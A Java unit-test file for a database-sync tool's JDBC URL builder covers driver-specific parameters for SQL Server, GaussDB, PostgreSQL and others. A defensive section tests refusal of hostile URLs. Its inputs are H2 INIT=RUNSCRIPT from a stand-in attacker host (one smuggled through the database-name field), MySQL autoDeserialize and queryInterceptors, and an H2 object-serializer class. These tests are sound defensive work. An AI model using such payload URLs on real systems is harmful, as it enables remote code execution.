package com.qqmu.jync.service.connection;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import org.junit.jupiter.api.Test;

import com.qqmu.jync.config.SyncProperties;
import com.qqmu.jync.model.DatabaseConfig;
import com.qqmu.jync.model.DatabaseType;

/**
 * A SQL Server named instance is addressed without a port: the driver asks the SQL Browser
 * which port the instance listens on. Pinning 1433 — the default instance's port — makes
 * every connection to a named instance time out, so a blank port has to stay blank in the
 * URL for SQL Server only. Every other preset keeps its usual default when the field is left
 * empty.
 */
class DataSourceManagerJdbcUrlTest {

    private final DataSourceManager manager =
            new DataSourceManager(null, null, new SyncProperties());

    private DatabaseConfig config(DatabaseType type, String host, Integer port) {
        DatabaseConfig c = new DatabaseConfig();
        c.setName("c");
        c.setType(type);
        c.setHost(host);
        c.setPort(port);
        c.setDatabaseName("db");
        return c;
    }

    @Test
    void sqlServerBlankPortOmitsThePortSoTheInstanceCanBeResolved() {
        DatabaseConfig c = config(DatabaseType.SQLSERVER, "172.16.0.10\\SQLEXPRESS", null);

        String url = manager.buildJdbcUrl(c);

        assertThat(url)
                .startsWith("jdbc:sqlserver://172.16.0.10\\SQLEXPRESS;databaseName=db;")
                .doesNotContain(":1433");
    }

    @Test
    void sqlServerBlankPortKeepsAnInstanceNameFromExtraParams() {
        DatabaseConfig c = config(DatabaseType.SQLSERVER, "172.16.0.10", null);
        c.setExtraParams("instanceName=SQLEXPRESS");

        String url = manager.buildJdbcUrl(c);

        assertThat(url)
                .contains("jdbc:sqlserver://172.16.0.10;databaseName=db;")
                .contains(";instanceName=SQLEXPRESS")
                .doesNotContain(":1433");
    }

    @Test
    void sqlServerUrlsGetTheClientStatementCacheOnce() {
        String url = manager.buildJdbcUrl(config(DatabaseType.SQLSERVER, "h", 1433));
        assertThat(url).contains(";disableStatementPooling=false")
                .contains(";statementPoolingCacheSize=50");
        assertThat(url.indexOf("disableStatementPooling="))
                .isEqualTo(url.lastIndexOf("disableStatementPooling="));
    }

    @Test
    void anExplicitSqlServerStatementPoolSettingIsRespected() {
        DatabaseConfig c = config(DatabaseType.SQLSERVER, "h", 1433);
        c.setCustomUrl("jdbc:sqlserver://h;databaseName=db;disableStatementPooling=true");

        String url = manager.buildJdbcUrl(c);
        assertThat(url).contains("disableStatementPooling=true")
                .doesNotContain("disableStatementPooling=false")
                .contains("statementPoolingCacheSize=50");
    }

    @Test
    void sqlServerExplicitPortIsStillPinned() {
        DatabaseConfig c = config(DatabaseType.SQLSERVER, "172.16.0.10", 1450);

        String url = manager.buildJdbcUrl(c);

        assertThat(url).contains("jdbc:sqlserver://172.16.0.10:1450;databaseName=db;");
    }

    /**
     * GaussDB's driver defaults {@code blobMode=on}, binding binary values as Oracle's
     * {@code blob}; Jync's GaussDB mapping creates {@code bytea} columns. The connection
     * has to ask for bytea semantics or every binary sync fails at bind time. The driver's
     * batch fast path ({@code batchMode}) stays untouched.
     */
    @Test
    void gaussDbConnectionsBindBinaryValuesAsBytea() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "192.168.1.10", 5160);

        String url = manager.buildJdbcUrl(c);

        assertThat(url).isEqualTo("jdbc:gaussdb://192.168.1.10:5160/db?reWriteBatchedInserts=true&preparedStatementCacheQueries=1024&batchMode=off&blobMode=off&stringtype=unspecified");
    }

    /**
     * pgjdbc sends a String as varchar by default, and PostgreSQL has no implicit
     * varchar→uuid conversion — a uuid cursor answers "operator does not exist: uuid <=
     * character varying". Sending string parameters as unknown lets the server infer the
     * column's own type.
     */
    @Test
    void postgresConnectionsSendStringsAsUnknown() {
        DatabaseConfig c = config(DatabaseType.POSTGRESQL, "192.168.1.10", 5432);

        assertThat(manager.buildJdbcUrl(c))
                .isEqualTo("jdbc:postgresql://192.168.1.10:5432/db?reWriteBatchedInserts=true&preparedStatementCacheQueries=1024&stringtype=unspecified");
    }

    @Test
    void anExplicitStringtypeOnAPostgresUrlIsRespected() {
        DatabaseConfig c = config(DatabaseType.POSTGRESQL, "h", 5432);
        c.setCustomUrl("jdbc:postgresql://h:5432/db?stringtype=varchar");

        assertThat(manager.buildJdbcUrl(c))
                .isEqualTo("jdbc:postgresql://h:5432/db?stringtype=varchar"
                        + "&reWriteBatchedInserts=true");
    }

    @Test
    void otherProductsDoNotGetThePostgresStringtype() {
        DatabaseConfig c = config(DatabaseType.MYSQL, "h", 3306);

        assertThat(manager.buildJdbcUrl(c)).doesNotContain("stringtype");
    }

    @Test
    void aCustomGaussDbUrlGetsBlobModeOffToo() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "ignored", 8000);
        c.setCustomUrl("jdbc:gaussdb://192.168.1.10:5160/db?batchMode=on");

        assertThat(manager.buildJdbcUrl(c))
                .isEqualTo("jdbc:gaussdb://192.168.1.10:5160/db?batchMode=on&blobMode=off&stringtype=unspecified");
    }

    @Test
    void blobModeTextInsideAnotherValueIsNotAnExplicitSetting() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "h", 8000);
        c.setCustomUrl("jdbc:gaussdb://h:8000/db?note=xblobMode=on");

        assertThat(manager.buildJdbcUrl(c))
                .isEqualTo("jdbc:gaussdb://h:8000/db?note=xblobMode=on&reWriteBatchedInserts=true&batchMode=off&blobMode=off&stringtype=unspecified");
    }

    @Test
    void aSemicolonInsideAQueryValueDoesNotCountAsASetting() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "h", 8000);
        c.setCustomUrl("jdbc:gaussdb://h:8000/db?options=a;blobMode=on");

        assertThat(manager.buildJdbcUrl(c))
                .isEqualTo("jdbc:gaussdb://h:8000/db?options=a;blobMode=on&reWriteBatchedInserts=true&batchMode=off&blobMode=off&stringtype=unspecified");
    }

    @Test
    void aTrailingSemicolonOnAQueryUrlDoesNotSwallowTheBlobModePair() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "h", 8000);
        c.setCustomUrl("jdbc:gaussdb://h:8000/db?currentSchema=public;");

        assertThat(manager.buildJdbcUrl(c))
                .isEqualTo("jdbc:gaussdb://h:8000/db?currentSchema=public;&reWriteBatchedInserts=true&batchMode=off&blobMode=off&stringtype=unspecified");
    }

    @Test
    void aSemicolonStyleGaussDbUrlGetsASemicolonSeparatedStringtype() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "h", 8000);
        c.setCustomUrl("jdbc:gaussdb://h:8000/db;batchMode=on");

        assertThat(manager.buildJdbcUrl(c)).isEqualTo(
                "jdbc:gaussdb://h:8000/db;batchMode=on;blobMode=off;stringtype=unspecified");
    }

    @Test
    void anExplicitStringtypeInASemicolonStyleGaussDbUrlIsRespected() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "h", 8000);
        c.setCustomUrl("jdbc:gaussdb://h:8000/db;stringtype=varchar");

        assertThat(manager.buildJdbcUrl(c)).isEqualTo(
                "jdbc:gaussdb://h:8000/db;stringtype=varchar;reWriteBatchedInserts=true;batchMode=off;blobMode=off");
    }

    @Test
    void anExplicitBlobModeSettingIsNotOverridden() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "h", 8000);
        c.setExtraParams("blobMode=on");

        assertThat(manager.buildJdbcUrl(c)).contains("blobMode=on");
    }

    @Test
    void gaussDbBatchModeIsOffUnlessTheOperatorOverridesIt() {
        // The driver's native batchMode conflicts with reWriteBatchedInserts after a
        // server-side statement switch; default it off, but respect an explicit override
        // (and drop the conflicting rewrite flag when batchMode=on is requested).
        assertThat(manager.buildJdbcUrl(config(DatabaseType.GAUSSDB, "h", 8000)))
                .contains("batchMode=off")
                .contains("reWriteBatchedInserts=true");

        DatabaseConfig explicit = config(DatabaseType.GAUSSDB, "h", 8000);
        explicit.setExtraParams("batchMode=on");
        assertThat(manager.buildJdbcUrl(explicit))
                .contains("batchMode=on")
                .contains("reWriteBatchedInserts=false");
    }

    @Test
    void aSemicolonInsideAQueryValueDoesNotMasqueradeAsBatchMode() {
        DatabaseConfig c = config(DatabaseType.GAUSSDB, "h", 8000);
        c.setCustomUrl("jdbc:gaussdb://h:8000/db?options=a;batchMode=on&reWriteBatchedInserts=true");

        String url = manager.buildJdbcUrl(c);

        assertThat(url).contains("options=a;batchMode=on")
                .contains("reWriteBatchedInserts=true")
                .contains("batchMode=off")
                .doesNotContain("reWriteBatchedInserts=false");
    }

    @Test
    void customUrlsEndingWithASeparatorDoNotGetADoubleSeparator() {
        DatabaseConfig query = config(DatabaseType.MYSQL, "h", 3306);
        query.setCustomUrl("jdbc:mysql://h:3306/db?");
        query.setExtraParams("useSSL=false");
        assertThat(manager.buildJdbcUrl(query))
                .startsWith("jdbc:mysql://h:3306/db?useSSL=false")
                .doesNotContain("?&");

        DatabaseConfig semicolon = config(DatabaseType.GAUSSDB, "h", 8000);
        semicolon.setCustomUrl("jdbc:gaussdb://h:8000/db;");
        semicolon.setExtraParams("currentSchema=public");
        assertThat(manager.buildJdbcUrl(semicolon))
                .startsWith("jdbc:gaussdb://h:8000/db;currentSchema=public")
                .doesNotContain(";;");
    }

    @Test
    void mysqlTinyIntFlagInsideAQueryValueIsNotRewrittenAsAParameter() {
        DatabaseConfig c = config(DatabaseType.MYSQL, "h", 3306);
        c.setCustomUrl("jdbc:mysql://h:3306/db?options=a;tinyInt1isBit=true");

        String url = manager.buildJdbcUrl(c);

        assertThat(url).contains("options=a;tinyInt1isBit=true")
                .contains("&tinyInt1isBit=false");
    }

    @Test
    void otherPresetsKeepTheirBinaryBindingMode() {
        // PostgreSQL, openGauss, KingbaseES and GaussDB all get the stringtype fix that lets
        // a text-bound json/uuid reach the native column. KingbaseES was verified with the
        // kingbase8 9.0.1 driver and GaussDB with the Huawei gaussdbjdbc driver.
        assertThat(manager.buildJdbcUrl(config(DatabaseType.POSTGRESQL, "h", 5432)))
                .isEqualTo("jdbc:postgresql://h:5432/db?reWriteBatchedInserts=true&preparedStatementCacheQueries=1024&stringtype=unspecified")
                .doesNotContain("blobMode");
        assertThat(manager.buildJdbcUrl(config(DatabaseType.OPENGAUSS, "h", 5432)))
                .isEqualTo("jdbc:opengauss://h:5432/db?reWriteBatchedInserts=true&preparedStatementCacheQueries=1024&batchMode=off&stringtype=unspecified")
                .doesNotContain("blobMode");
        assertThat(manager.buildJdbcUrl(config(DatabaseType.KINGBASE, "h", 54321)))
                .isEqualTo("jdbc:kingbase8://h:54321/db?reWriteBatchedInserts=true&preparedStatementCacheQueries=1024&stringtype=unspecified")
                .doesNotContain("blobMode");
        // GaussDB also carries batchMode=off and blobMode=off; stringtype follows them.
        assertThat(manager.buildJdbcUrl(config(DatabaseType.GAUSSDB, "h", 8000)))
                .isEqualTo("jdbc:gaussdb://h:8000/db?reWriteBatchedInserts=true&preparedStatementCacheQueries=1024&batchMode=off&blobMode=off&stringtype=unspecified");
        assertThat(manager.buildJdbcUrl(config(DatabaseType.HIGHGO, "h", 5866)))
                .isEqualTo("jdbc:highgo://h:5866/db?reWriteBatchedInserts=true&preparedStatementCacheQueries=1024&stringtype=unspecified");
        // Vastbase uses the openGauss-derived driver: batchMode must be off when rewrite is on.
        assertThat(manager.buildJdbcUrl(config(DatabaseType.VASTBASE, "h", 5432)))
                .contains("reWriteBatchedInserts=true")
                .contains("batchMode=off")
                .doesNotContain("stringtype");
    }

    @Test
    void anExplicitOpenGaussBatchModeIsRespectedAndAvoidsTheRewriteConflict() {
        DatabaseConfig on = config(DatabaseType.OPENGAUSS, "h", 5432);
        on.setCustomUrl("jdbc:opengauss://h:5432/db?batchMode=on&stringtype=unspecified");
        assertThat(manager.buildJdbcUrl(on))
                .contains("batchMode=on")
                .doesNotContain("reWriteBatchedInserts=true");

        DatabaseConfig off = config(DatabaseType.OPENGAUSS, "h", 5432);
        off.setCustomUrl("jdbc:opengauss://h:5432/db?batchMode=off&stringtype=unspecified");
        assertThat(manager.buildJdbcUrl(off))
                .contains("batchMode=off")
                .contains("reWriteBatchedInserts=true");
    }

    @Test
    void otherPresetsStillUseTheirDefaultPortWhenTheFieldIsBlank() {
        assertThat(manager.buildJdbcUrl(config(DatabaseType.MYSQL, "h", null)))
                .startsWith("jdbc:mysql://h:3306/db");
        assertThat(manager.buildJdbcUrl(config(DatabaseType.ORACLE, "h", null)))
                .isEqualTo("jdbc:oracle:thin:@//h:1521/db");
    }

    // —— URL 属性注入:黑名单必须覆盖 customUrl 与模板插值,不只是 extraParams ——

    @Test
    void aDamengUrlCarriesNoPathBecauseTheDriverReadsItAsASchema() {
        DatabaseConfig c = config(DatabaseType.DM, "h", 5236);
        c.setDatabaseName("DAMENG");

        assertThat(manager.buildJdbcUrl(c)).isEqualTo("jdbc:dm://h:5236");
    }

    @Test
    void aCustomUrlCarryingADangerousPropertyIsRefused() {
        DatabaseConfig c = config(DatabaseType.MYSQL, "h", 3306);
        c.setCustomUrl("jdbc:mysql://h/db?autoDeserialize=true&queryInterceptors=x");
        assertThatThrownBy(() -> manager.buildJdbcUrl(c))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessage("error.connection.url.unsafe");
    }

    @Test
    void anH2InitRunscriptUrlIsRefused() {
        DatabaseConfig c = config(DatabaseType.H2, "h", 9092);
        c.setCustomUrl("jdbc:h2:mem:pwn;INIT=RUNSCRIPT FROM 'http://attacker/e.sql'");
        assertThatThrownBy(() -> manager.buildJdbcUrl(c))
                .hasMessage("error.connection.url.unsafe");
    }

    @Test
    void aDatabaseNameSmugglingAPropertyIsRefused() {
        DatabaseConfig c = config(DatabaseType.H2, "h", 9092);
        c.setDatabaseName("x;INIT=RUNSCRIPT FROM 'http://attacker/e.sql'");
        assertThatThrownBy(() -> manager.buildJdbcUrl(c))
                .hasMessage("error.connection.url.unsafe");
    }

    @Test
    void aConnectionPointingAtTheOwnMetadataStoreIsRefused() {
        org.springframework.test.util.ReflectionTestUtils.setField(manager, "metadataUrl",
                "jdbc:h2:file:./data/jync;MODE=MySQL;AUTO_SERVER=TRUE");
        DatabaseConfig c = config(DatabaseType.H2, "h", 9092);
        c.setCustomUrl("jdbc:h2:file:./data/jync;MODE=MySQL;AUTO_SERVER=TRUE");
        assertThatThrownBy(() -> manager.buildJdbcUrl(c))
                .hasMessage("error.connection.url.selfMetadata");
    }

    @Test
    void anOrdinaryCustomUrlStillPasses() {
        DatabaseConfig c = config(DatabaseType.MYSQL, "h", 3306);
        c.setCustomUrl("jdbc:mysql://h:3306/db?useSSL=false&serverTimezone=UTC");
        assertThat(manager.buildJdbcUrl(c)).contains("jdbc:mysql://h:3306/db");
    }

    @Test
    void aPercentEncodedDangerousKeyIsStillRefused() {
        // Connector/J URL-decodes query keys, so %61utoDeserialize becomes autoDeserialize.
        DatabaseConfig c = config(DatabaseType.MYSQL, "h", 3306);
        c.setCustomUrl("jdbc:mysql://h/db?%61utoDeserialize=true");
        assertThatThrownBy(() -> manager.buildJdbcUrl(c))
                .hasMessage("error.connection.url.unsafe");
    }

    @Test
    void aLoopbackTcpUrlPointingAtTheOwnMetadataStoreIsRefused() {
        org.springframework.test.util.ReflectionTestUtils.setField(manager, "metadataUrl",
                "jdbc:h2:file:./data/jync;MODE=MySQL;AUTO_SERVER=TRUE");
        DatabaseConfig c = config(DatabaseType.H2, "localhost", 9092);
        c.setDatabaseName("./data/jync");   // the H2 preset builds tcp://localhost:9092/./data/jync
        assertThatThrownBy(() -> manager.buildJdbcUrl(c))
                .hasMessage("error.connection.url.selfMetadata");
    }

    @Test
    void aRemoteH2TcpConnectionIsNotMistakenForTheMetadataStore() {
        org.springframework.test.util.ReflectionTestUtils.setField(manager, "metadataUrl",
                "jdbc:h2:file:./data/jync;MODE=MySQL;AUTO_SERVER=TRUE");
        DatabaseConfig c = config(DatabaseType.H2, "dbserver.example.com", 9092);
        c.setDatabaseName("./data/jync");
        assertThat(manager.buildJdbcUrl(c))
                .contains("jdbc:h2:tcp://dbserver.example.com:9092/");
    }

    @Test
    void anH2JavaObjectSerializerPropertyIsRefused() {
        DatabaseConfig c = config(DatabaseType.H2, "h", 9092);
        c.setCustomUrl("jdbc:h2:mem:x;JAVA_OBJECT_SERIALIZER=org.example.Evil");
        assertThatThrownBy(() -> manager.buildJdbcUrl(c))
                .hasMessage("error.connection.url.unsafe");
    }

    @Test
    void aConfiguredSocketTimeoutIsAppendedPerDriver() {
        SyncProperties props = new SyncProperties();
        props.setJdbcSocketTimeoutMs(60_000);
        DataSourceManager m = new DataSourceManager(null, null, props);
        assertThat(m.buildJdbcUrl(config(DatabaseType.MYSQL, "h", 3306)))
                .contains("socketTimeout=60000");          // Connector/J milliseconds
        assertThat(m.buildJdbcUrl(config(DatabaseType.POSTGRESQL, "h", 5432)))
                .contains("socketTimeout=60");            // pgjdbc seconds
    }

    @Test
    void socketTimeoutIsOffByDefault() {
        assertThat(manager.buildJdbcUrl(config(DatabaseType.MYSQL, "h", 3306)))
                .doesNotContain("socketTimeout");
    }
}
